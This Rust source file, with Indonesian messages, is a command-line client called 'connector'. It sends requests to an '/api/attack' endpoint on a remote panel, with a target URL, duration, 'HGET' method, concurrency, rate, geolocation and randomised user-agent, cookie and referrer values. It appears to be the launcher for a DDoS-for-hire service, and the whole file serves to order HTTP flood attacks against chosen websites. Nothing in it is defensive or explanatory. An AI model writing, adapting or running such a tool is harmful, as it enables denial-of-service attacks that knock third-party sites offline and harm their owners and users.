use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::time::Duration;

const DEFAULT_HOST: &str = match option_env!("LARP_DL_HOST") {
    Some(v) => v,
    None => "127.0.0.1",
};
const DEFAULT_PORT: u16 = 3202;
const DEFAULT_KEY: &str = match option_env!("LARP_API_KEY") {
    Some(v) => v,
    None => "",
};

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();

    let mut host = DEFAULT_HOST.to_string();
    let mut port: u16 = DEFAULT_PORT;
    let mut key = DEFAULT_KEY.to_string();
    let mut target = String::new();
    let mut time: u64 = 60;
    let mut concurrent: u64 = 1;
    let mut rate: f64 = 105.0;
    let mut geo = "UA".to_string();
    let mut method = "HGET".to_string();
    let mut ver = "2".to_string();
    let mut ua = "random".to_string();
    let mut cookie = "random".to_string();
    let mut reff = "random".to_string();
    let mut raw_path: Option<String> = None;

    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        let next = |i: usize| -> Option<String> { args.get(i + 1).cloned() };
        match a {
            "--host" => {
                if let Some(v) = next(i) {
                    host = v;
                    i += 1;
                }
            }
            "--port" => {
                if let Some(v) = next(i) {
                    if let Ok(p) = v.parse() {
                        port = p;
                    }
                    i += 1;
                }
            }
            "--key" => {
                if let Some(v) = next(i) {
                    key = v;
                    i += 1;
                }
            }
            "--time" => {
                if let Some(v) = next(i) {
                    if let Ok(p) = v.parse() {
                        time = p;
                    }
                    i += 1;
                }
            }
            "--concurrent" => {
                if let Some(v) = next(i) {
                    if let Ok(p) = v.parse() {
                        concurrent = p;
                    }
                    i += 1;
                }
            }
            "--rate" => {
                if let Some(v) = next(i) {
                    if let Ok(p) = v.parse() {
                        rate = p;
                    }
                    i += 1;
                }
            }
            "--geo" => {
                if let Some(v) = next(i) {
                    geo = v;
                    i += 1;
                }
            }
            "--method" => {
                if let Some(v) = next(i) {
                    method = v;
                    i += 1;
                }
            }
            "--ver" => {
                if let Some(v) = next(i) {
                    ver = v;
                    i += 1;
                }
            }
            "--ua" => {
                if let Some(v) = next(i) {
                    ua = v;
                    i += 1;
                }
            }
            "--cookie" => {
                if let Some(v) = next(i) {
                    cookie = v;
                    i += 1;
                }
            }
            "--ref" => {
                if let Some(v) = next(i) {
                    reff = v;
                    i += 1;
                }
            }
            "--url" => {
                if let Some(v) = next(i) {
                    target = v;
                    i += 1;
                }
            }
            "--path" => {
                if let Some(v) = next(i) {
                    raw_path = Some(v);
                    i += 1;
                }
            }
            "-h" | "--help" => {
                usage();
                return;
            }
            _ => {
                if a.starts_with('-') {
                    eprintln!("argumen tidak dikenal: {a}");
                    usage();
                    std::process::exit(1);
                }
                if target.is_empty() {
                    target = a.to_string();
                } else if let Ok(p) = a.parse::<u64>() {
                    time = p;
                }
            }
        }
        i += 1;
    }

    let path = match raw_path {
        Some(p) => {
            if p.starts_with('/') {
                p
            } else {
                format!("/{p}")
            }
        }
        None => {
            if target.is_empty() {
                eprintln!("target wajib (atau pakai --path)");
                usage();
                std::process::exit(1);
            }
            format!(
                "/api/attack?key={}&target={}&time={}&method={}&concurrent={}&rate={}&geo={}&ver={}&ua={}&cookie={}&ref={}",
                enc(&key),
                enc(&target),
                time,
                enc(&method),
                concurrent,
                rate,
                enc(&geo),
                enc(&ver),
                enc(&ua),
                enc(&cookie),
                enc(&reff),
            )
        }
    };

    match call_api(&host, port, &path) {
        Ok(resp) => {
            println!("{resp}");
        }
        Err(e) => {
            eprintln!("gagal konek ke {host}:{port}: {e}");
            std::process::exit(1);
        }
    }
}

fn call_api(host: &str, port: u16, path: &str) -> std::io::Result<String> {
    let addr = format!("{host}:{port}");
    let sock_addr = addr
        .to_socket_addrs()?
        .next()
        .ok_or_else(|| std::io::Error::new(std::io::ErrorKind::Other, "alamat tidak resolve"))?;

    let mut stream = TcpStream::connect_timeout(&sock_addr, Duration::from_secs(10))?;
    stream.set_read_timeout(Some(Duration::from_secs(30)))?;
    stream.set_write_timeout(Some(Duration::from_secs(10)))?;

    let req = format!(
        "GET {path} HTTP/1.1\r\nHost: {addr}\r\nUser-Agent: connector/1.0\r\nAccept: application/json\r\nConnection: close\r\n\r\n"
    );
    stream.write_all(req.as_bytes())?;
    stream.flush()?;

    let mut out = Vec::new();
    stream.read_to_end(&mut out)?;
    Ok(String::from_utf8_lossy(&out).into_owned())
}

fn enc(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for b in s.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(b as char)
            }
            _ => {
                out.push('%');
                out.push(hex(b >> 4));
                out.push(hex(b & 0xf));
            }
        }
    }
    out
}

fn hex(n: u8) -> char {
    match n {
        0..=9 => (b'0' + n) as char,
        _ => (b'A' + (n - 10)) as char,
    }
}

fn usage() {
    eprintln!("Pemakaian:");
    eprintln!("  connector [target] [--time 60] [--concurrent 1] [--rate 105] [--geo UA]");
    eprintln!("            [--method HGET] [--ver 2] [--ua random] [--cookie random] [--ref random]");
    eprintln!("            [--host {DEFAULT_HOST}] [--port {DEFAULT_PORT}] [--key ...] [--path ...]");
    eprintln!();
    eprintln!("Contoh:");
    eprintln!("  connector https://example.com --time 60 --concurrent 1 --rate 105 --geo UA");
    eprintln!("  connector --path '/api/attack?key=<api-key>&target=https%3A%2F%2Fexample.com&time=60&method=HGET&concurrent=1&rate=105&geo=UA&ver=2&ua=random&cookie=random&ref=random'");
}
